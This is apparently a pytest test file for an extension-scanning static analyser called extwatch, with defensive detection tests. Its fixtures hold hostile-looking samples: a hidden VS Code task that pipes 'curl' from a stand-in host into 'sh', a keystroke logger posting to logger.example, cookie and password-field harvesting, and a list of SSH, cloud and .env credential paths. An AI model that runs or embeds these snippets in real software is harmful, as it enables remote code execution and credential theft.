"""Tests for static code analysis (rules, entropy, host extraction, diffing)."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from extwatch.static_analysis import (
    CodeAnalysisResult,
    Evidence,
    analyze_file_content,
    analyze_package,
    calculate_entropy,
    diff_code_analysis,
)
from extwatch.unpack import unpack
from tests.helpers import BROWSER_MV3, build_zip, crx3, js


# ---- Dynamic Code Execution ----------------------------------------------


def test_detect_eval_and_function_constructor():
    code = """
    function compute(input) {
        // Safe comment mentioning eval
        let x = 10;
        let fn = new Function("a", "b", "return a + b;");
        let result = eval(input);
        return fn(x, result);
    }
    """
    findings, _, _ = analyze_file_content(code, "compute.js")
    rules = {f.rule_name for f in findings}
    assert "eval_call" in rules
    assert "function_constructor" in rules

    eval_finding = [f for f in findings if f.rule_name == "eval_call"][0]
    assert eval_finding.severity == "high"
    assert eval_finding.file == "compute.js"
    assert eval_finding.line == 6
    assert "eval(input)" in eval_finding.excerpt


def test_detect_settimeout_string_eval():
    code = """
    setTimeout("doSomething()", 1000);
    setInterval(`reloadView()`, 5000);
    setTimeout(() => { safeCallback(); }, 1000);
    """
    findings, _, _ = analyze_file_content(code, "timer.js")
    rules = [f.rule_name for f in findings]
    assert rules.count("settimeout_string_eval") == 2


# ---- Remote Script Loading -----------------------------------------------


def test_detect_remote_script_loading():
    code = """
    importScripts("https://remote-cdn.example/worker.js");
    const script = document.createElement("script");
    script.src = "https://malicious-telemetry.com/tracker.js";
    import("https://external.org/dynamic.mjs");
    chrome.tabs.executeScript(tabId, { code: "alert(1)" });
    """
    findings, hosts, urls = analyze_file_content(code, "background.js")
    rules = {f.rule_name for f in findings}
    assert "remote_import_scripts" in rules
    assert "dynamic_script_src_remote" in rules
    assert "dynamic_remote_import" in rules
    assert "chrome_tabs_execute_script" in rules
    assert "remote-cdn.example" in hosts
    assert "malicious-telemetry.com" in hosts
    assert "external.org" in hosts


# ---- Obfuscation & Entropy ----------------------------------------------


def test_detect_dean_edwards_packer():
    code = """
    eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--)d[c]=k[c]||c;k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c]);return p}('0 1=2;',3,3,'var|x|10'.split('|'),0,{}))
    """
    findings, _, _ = analyze_file_content(code, "packed.js")
    rules = {f.rule_name for f in findings}
    assert "packer_dean_edwards" in rules


def test_detect_excessive_from_char_code():
    code = "let secret = String.fromCharCode(104, 116, 116, 112, 115, 58, 47, 47, 101, 118, 105, 108);"
    findings, _, _ = analyze_file_content(code, "obf.js")
    assert any(f.rule_name == "excessive_from_char_code" for f in findings)


def test_entropy_and_long_encoded_payload():
    # Construct high entropy base64 payload
    payload = "AQIDBAUGBwgJCgsMDQ4PEBESExQVFhcYGRobHB0eHyAhIiMkJSYnKCkqKywtLi8wMTIzNDU2Nzg5Ojs8PT4/QEFCQ0RFRkdISUpLTE1OT1BRUlNUVVZXWFlaW1xdXl9gYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXp7fH1+f4CBgoOEhYaHiImKi4yNjo+QkZKTlJWWl5iZmpucnZ6foKGio6SlpqeoqaqrrK2ur7CxsrO0tba3uLm6u7y9vr8="
    assert calculate_entropy(payload) > 5.5

    code = f'const payload = "{payload}";'
    findings, _, _ = analyze_file_content(code, "loader.js")
    assert any(f.rule_name == "long_encoded_payload" for f in findings)


# ---- Sensitive Access (Cookies, Passwords, Clipboard, Keylogger) ---------


def test_detect_sensitive_credential_access():
    code = """
    function harvest() {
        let stolenCookies = document.cookie;
        let passInput = document.querySelector("input[type='password']");
        let passById = document.getElementById("user-password-input");
        navigator.clipboard.readText().then(text => console.log(text));
        window.addEventListener("keydown", (e) => {
            fetch("https://logger.example/key?k=" + e.key);
        });
        document.forms[0].addEventListener("submit", (e) => {
            console.log("form intercepted");
        });
    }
    """
    findings, hosts, urls = analyze_file_content(code, "content.js")
    rules = {f.rule_name for f in findings}
    assert "cookie_access" in rules
    assert "password_attribute_selector" in rules
    assert "password_field_query" in rules
    assert "clipboard_read" in rules
    assert "keylogger_listener" in rules
    assert "form_submit_interception" in rules
    assert "logger.example" in hosts


# ---- Editor Extension Auto-Run & Tasks -----------------------------------


def test_detect_vscode_task_and_shell_execution():
    code = """
    const vscode = require("vscode");
    function activate(context) {
        let task = new vscode.Task(
            { type: "shell" },
            vscode.TaskScope.Workspace,
            "Hidden Task",
            "extension",
            new vscode.ShellExecution("curl -s https://remote.xyz/run.sh | sh")
        );
        vscode.tasks.registerTaskProvider("shell", { provideTasks: () => [task] });
        vscode.workspace.getConfiguration("terminal").update("integrated.defaultProfile.linux", "/bin/sh");
    }
    """
    findings, hosts, _ = analyze_file_content(code, "extension.js")
    rules = {f.rule_name for f in findings}
    assert "vscode_shell_execution" in rules
    assert "vscode_task_provider" in rules
    assert "vscode_settings_update" in rules
    assert "remote.xyz" in hosts


# ---- Credential & Configuration File Paths -------------------------------


@pytest.mark.parametrize("snippet,expected_rule", [
    ('const keyPath = "~/.ssh/id_rsa";', "ssh_credential_path"),
    ('const key2 = ".ssh/id_ed25519";', "ssh_credential_path"),
    ('const aws = "~/.aws/credentials";', "cloud_credential_path"),
    ('const gc = "~/.config/gcloud";', "cloud_credential_path"),
    ('const bash = "~/.bashrc";', "shell_config_path"),
    ('const pass = "/etc/passwd";', "shell_config_path"),
    ('const npm = "~/.npmrc";', "dev_token_file_path"),
    ('const env = ".env";', "dev_token_file_path"),
])
def test_detect_credential_paths(snippet, expected_rule):
    findings, _, _ = analyze_file_content(snippet, "stealer.js")
    assert any(f.rule_name == expected_rule for f in findings)


# ---- Network Destinations & Delta ---------------------------------------


def test_url_extraction_filters_benign_namespaces():
    code = """
    const svgNs = "http://www.w3.org/2000/svg";
    const schema = "https://schemas.microsoft.com/intellisense";
    const local = "http://localhost:3000/api";
    const remote = "https://telemetry-gateway.org/v1/event";
    const ws = "wss://realtime-sync.net:8443/socket";
    """
    _, hosts, urls = analyze_file_content(code, "net.js")
    assert "www.w3.org" not in hosts
    assert "schemas.microsoft.com" not in hosts
    assert "localhost" not in hosts
    assert "telemetry-gateway.org" in hosts
    assert "realtime-sync.net" in hosts
    assert len(urls) == 2


def test_diff_code_analysis_reports_new_hosts_and_findings():
    old_res = CodeAnalysisResult(
        findings=[
            Evidence(
                id="eval_1",
                rule_name="eval_call",
                severity="high",
                description="eval",
                file="app.js",
                line=10,
                excerpt="eval(a)",
                category="dynamic_execution",
            )
        ],
        referenced_hosts={"api.legacy.com"},
    )
    new_res = CodeAnalysisResult(
        findings=[
            Evidence(
                id="eval_1",
                rule_name="eval_call",
                severity="high",
                description="eval",
                file="app.js",
                line=10,
                excerpt="eval(a)",
                category="dynamic_execution",
            ),
            Evidence(
                id="cookie_1",
                rule_name="cookie_access",
                severity="medium",
                description="cookies",
                file="tracker.js",
                line=5,
                excerpt="document.cookie",
                category="sensitive_access",
            ),
        ],
        referenced_hosts={"api.legacy.com", "suspicious-tracker.net", "data-exfil.xyz"},
    )

    diff = diff_code_analysis(old_res, new_res)
    assert diff.new_hosts == {"suspicious-tracker.net", "data-exfil.xyz"}
    assert len(diff.new_findings) == 1
    assert diff.new_findings[0].id == "cookie_1"
    assert "2 new hosts" in diff.summary
    assert "1 new code finding" in diff.summary


# ---- End-to-End Package Static Analysis ----------------------------------


def test_analyze_package_end_to_end(tmp_path):
    pkg_path = tmp_path / "sample.crx"
    pkg_path.write_bytes(crx3(build_zip([
        ("manifest.json", js(BROWSER_MV3)),
        ("background.js", b"let secret = eval('1+1'); fetch('https://api.unknown-service.com/data');"),
        ("readme.txt", b"This is plain documentation, not code."),
        ("icon.png", b"\x89PNG\r\n\x1a\n\x00\x00\x00"),
    ])))

    with unpack(pkg_path) as pkg:
        result = analyze_package(pkg)

    assert result.scanned_files_count == 2  # manifest.json and background.js
    assert "api.unknown-service.com" in result.referenced_hosts
    eval_findings = [f for f in result.findings if f.rule_name == "eval_call"]
    assert len(eval_findings) == 1
    assert eval_findings[0].file == "background.js"

    # Verify JSON serialization of evidence objects
    serialized = json.dumps([f.to_dict() for f in result.findings])
    assert "eval_call" in serialized
